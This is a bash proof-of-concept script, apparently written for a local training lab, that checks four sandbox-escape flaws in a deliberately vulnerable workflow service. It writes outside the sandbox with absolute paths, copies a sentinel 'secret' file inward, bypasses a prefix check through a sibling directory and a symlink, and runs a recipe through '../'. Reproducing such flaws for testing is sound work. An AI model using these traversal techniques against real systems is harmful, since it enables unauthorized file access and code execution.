#!/usr/bin/env bash
# 脆弱な main ブランチで、4つの観点の欠陥が実際に起きることを確かめる（127.0.0.1 の演習環境専用）。
# 書き込み先はすべて教材用の架空の領域（/app/data の下）で、番兵は無害な固定文字列。
# シェルの設定ファイル・鍵ファイル・定期実行の設定のような、実害を伴う場所への書き込みは再現しない。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-26600}"
BASE_URL="http://127.0.0.1:${PORT}"
RUN_ID="$(date +%s)-${RANDOM}"
export BASE_URL RUN_ID

for cmd in curl python3 docker; do
  if ! command -v "$cmd" >/dev/null 2>&1; then
    echo "ERROR: required command not found: ${cmd}" >&2
    exit 1
  fi
done

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-workflow-sandbox-lab" and d.get("seed")=="workflow-sandbox-v1" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-workflow-sandbox-lab is not ready on ${BASE_URL} (not started, or another service on this port?)" >&2
  exit 1
fi

# コンテナの中のファイルの有無と中身を確かめる（docker compose exec の失敗を「書けなかった」と取り違えない）
fs_state() {
  local out
  if ! out="$(docker compose exec -T api python3 -c 'import json,os,sys
print(json.dumps({p: (open(p, encoding="utf-8", errors="replace").read(300) if os.path.isfile(p) else None) for p in sys.argv[1:]}))' "$@")"; then
    echo "ERROR: docker compose exec failed; cannot inspect files in the container" >&2
    exit 1
  fi
  printf '%s' "$out"
}

# HTTP の補助は、ほかの利用者から推測・差し替えされない一時ディレクトリに置く（作る前に後片付けを登録する）
TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT
export LABHTTP="${TMP_DIR}/labhttp.py"

cat > "$LABHTTP" <<'PY'
import json, os, urllib.error, urllib.request

BASE = os.environ["BASE_URL"]
TOKEN_A = "tok_operator_a"
TOKEN_B = "tok_operator_b"


def call(method, path, token=None, payload=None):
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    if data is not None:
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            raw, st = r.read().decode("utf-8"), r.status
    except urllib.error.HTTPError as e:
        raw, st = e.read().decode("utf-8"), e.code
    try:
        return st, json.loads(raw) if raw else None
    except ValueError:
        return st, raw


def execute(token, module, params):
    return call("POST", "/api/modules/execute", token, {"module": module, "params": params})
PY

echo "=== [1] Layer 1: write modules outside the guard list accept absolute paths outside the sandbox ==="
python3 - <<'PY'
import os, sys
exec(open(os.environ["LABHTTP"], encoding="utf-8").read())
RUN = os.environ["RUN_ID"]
SENTINEL_MARK = "JUSNITY-DEMO-SENTINEL-7Q2K"

# 前回の修正で一覧に入れたモジュール（report.write_text）は、サンドボックス外の絶対パスを拒否する
st, b = execute(TOKEN_A, "report.write_text", {"output_path": f"/app/data/outside/guarded-{RUN}.txt", "content": "x"})
if st != 400:
    sys.exit(f"FAIL: expected report.write_text (guarded module) to refuse an absolute path outside the sandbox, got {st} {b}")
print(f"  guarded module report.write_text refused /app/data/outside/guarded-{RUN}.txt (HTTP {st})")

# 一覧に入っていない table.write_csv は '..' だけを拒否する（拒否リスト）
st, b = execute(TOKEN_A, "table.write_csv", {"file_path": "../outside/dotdot.csv", "rows": [["a"]]})
if st != 400:
    sys.exit(f"FAIL: expected table.write_csv to refuse a path containing '..', got {st} {b}")
print(f"  table.write_csv refused a path containing '..' (HTTP {st}); next, an absolute path without '..'")

# '..' を含まない絶対パスなら、サンドボックスの外にそのまま書ける
target = f"/app/data/outside/csv-{RUN}.csv"
st, b = execute(TOKEN_B, "table.write_csv", {"file_path": target, "rows": [["demo", RUN]]})
if st != 200:
    sys.exit(f"FAIL: expected table.write_csv to write {target}, got {st} {b}")
print(f"REPRODUCED Layer 1 (write): table.write_csv wrote {target} outside the sandbox (no '..', absolute path)")

# 検査がまったく無い files.copy で、サンドボックス外の番兵ファイルを中へ複写して読める
st, b = execute(TOKEN_A, "files.copy", {"source": "/app/data/demo_secret.txt", "destination": f"copied-{RUN}.txt"})
if st != 200:
    sys.exit(f"FAIL: expected files.copy to copy the sentinel from outside the sandbox, got {st} {b}")
st, f = call("GET", f"/api/sandbox/files/copied-{RUN}.txt", TOKEN_A)
if st != 200 or SENTINEL_MARK not in (f or {}).get("content", ""):
    sys.exit(f"FAIL: expected the copied sentinel to be readable inside the sandbox, got {st} {f}")
print("REPRODUCED Layer 1 (read): files.copy copied /app/data/demo_secret.txt (outside the sandbox) in, and its content was read back")

# 後から足したプラグインのモジュール（notes.append）も、検査を呼ばなければ外に書ける
target2 = f"/app/data/outside/note-{RUN}.txt"
st, b = execute(TOKEN_B, "notes.append", {"note_path": target2, "line": f"demo {RUN}"})
if st != 200:
    sys.exit(f"FAIL: expected plugin module notes.append to write {target2}, got {st} {b}")
print(f"REPRODUCED Layer 1 (plugin): notes.append (a module added later) wrote {target2}; path_params is metadata only")
PY
state="$(fs_state "/app/data/outside/csv-${RUN_ID}.csv" "/app/data/outside/note-${RUN_ID}.txt")"
if ! printf '%s' "$state" | python3 -c 'import json,os,sys; d=json.load(sys.stdin); r=os.environ["RUN_ID"]; sys.exit(0 if all(v and r in v for v in d.values()) else 1)'; then
  echo "FAIL: expected the files outside the sandbox to exist in the container, got ${state}" >&2
  exit 1
fi
echo "  confirmed in the container: both files exist outside /app/data/sandbox"

echo "=== [2] Layer 2: the shared guard compares strings (no canonical path, no separator) ==="
python3 - <<'PY'
import os, sys
exec(open(os.environ["LABHTTP"], encoding="utf-8").read())
RUN = os.environ["RUN_ID"]

# 名前の似た隣のディレクトリ（/app/data/sandbox_shadow）は、文字列の前方一致を通ってしまう
target = f"/app/data/sandbox_shadow/report-{RUN}.txt"
st, b = execute(TOKEN_A, "report.write_text", {"output_path": target, "content": f"shadow {RUN}"})
if st != 200:
    sys.exit(f"FAIL: expected the guarded module to accept the sibling directory {target}, got {st} {b}")
print(f"REPRODUCED Layer 2 (prefix): report.write_text wrote {target} — '/app/data/sandbox_shadow' starts with '/app/data/sandbox'")

# サンドボックスの中のリンク（shared -> /app/data）をたどると外に出る
st, b = execute(TOKEN_A, "report.write_text", {"output_path": f"shared/outside/link-{RUN}.txt", "content": f"link {RUN}"})
if st != 200:
    sys.exit(f"FAIL: expected the guarded module to accept a path through the symlink, got {st} {b}")
print(f"REPRODUCED Layer 2 (symlink): report.write_text accepted shared/outside/link-{RUN}.txt (the link points outside)")
PY
state="$(fs_state "/app/data/sandbox_shadow/report-${RUN_ID}.txt" "/app/data/outside/link-${RUN_ID}.txt")"
if ! printf '%s' "$state" | python3 -c 'import json,os,sys; d=json.load(sys.stdin); r=os.environ["RUN_ID"]; sys.exit(0 if all(v and r in v for v in d.values()) else 1)'; then
  echo "FAIL: expected both files to land outside the sandbox, got ${state}" >&2
  exit 1
fi
echo "  confirmed in the container: /app/data/sandbox_shadow/report-${RUN_ID}.txt and /app/data/outside/link-${RUN_ID}.txt exist"

echo "=== [3] Layer 3: the engine starts even when the sandbox is not configured ==="
l3_log="${TMP_DIR}/l3.log"
set +e
docker compose run --rm -T --no-deps --entrypoint env api -u LAB_SANDBOX_DIR \
  timeout 8 uvicorn main:app --host 127.0.0.1 --port 8000 >"$l3_log" 2>&1
l3_rc=$?
set -e
if [[ "$l3_rc" -ne 124 ]]; then
  echo "FAIL: expected the engine to keep running without LAB_SANDBOX_DIR (timeout exit 124), got exit ${l3_rc}" >&2
  tail -n 5 "$l3_log" >&2
  exit 1
fi
warn_line="$(grep -m1 'is missing' "$l3_log" || true)"
echo "REPRODUCED Layer 3: started without LAB_SANDBOX_DIR and kept serving for 8 seconds (warning only: ${warn_line})"

echo "=== [4] Layer 4: the recipe endpoint loads a recipe outside the bundled directory via ../ ==="
python3 - <<'PY'
import os, sys
exec(open(os.environ["LABHTTP"], encoding="utf-8").read())

st, b = call("GET", "/api/recipes", TOKEN_A)
if st != 200 or "maintenance_task" in (b or {}).get("recipes", []):
    sys.exit(f"FAIL: expected the bundled recipe list not to include maintenance_task, got {st} {b}")
print(f"  bundled recipes: {b['recipes']} (maintenance_task is not listed)")
st, b = call("POST", "/api/recipes/run", TOKEN_B, {"recipe": "../data/private_recipes/maintenance_task"})
if st != 200:
    sys.exit(f"FAIL: expected the recipe outside the bundled directory to run, got {st} {b}")
st, f = call("GET", "/api/sandbox/files/maintenance_marker.txt", TOKEN_B)
if st != 200 or "OUTSIDE-RECIPE-EXECUTED" not in (f or {}).get("content", ""):
    sys.exit(f"FAIL: expected the marker written by the outside recipe, got {st} {f}")
print("REPRODUCED Layer 4: recipe '../data/private_recipes/maintenance_task' (outside the bundled directory) was loaded and executed")
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
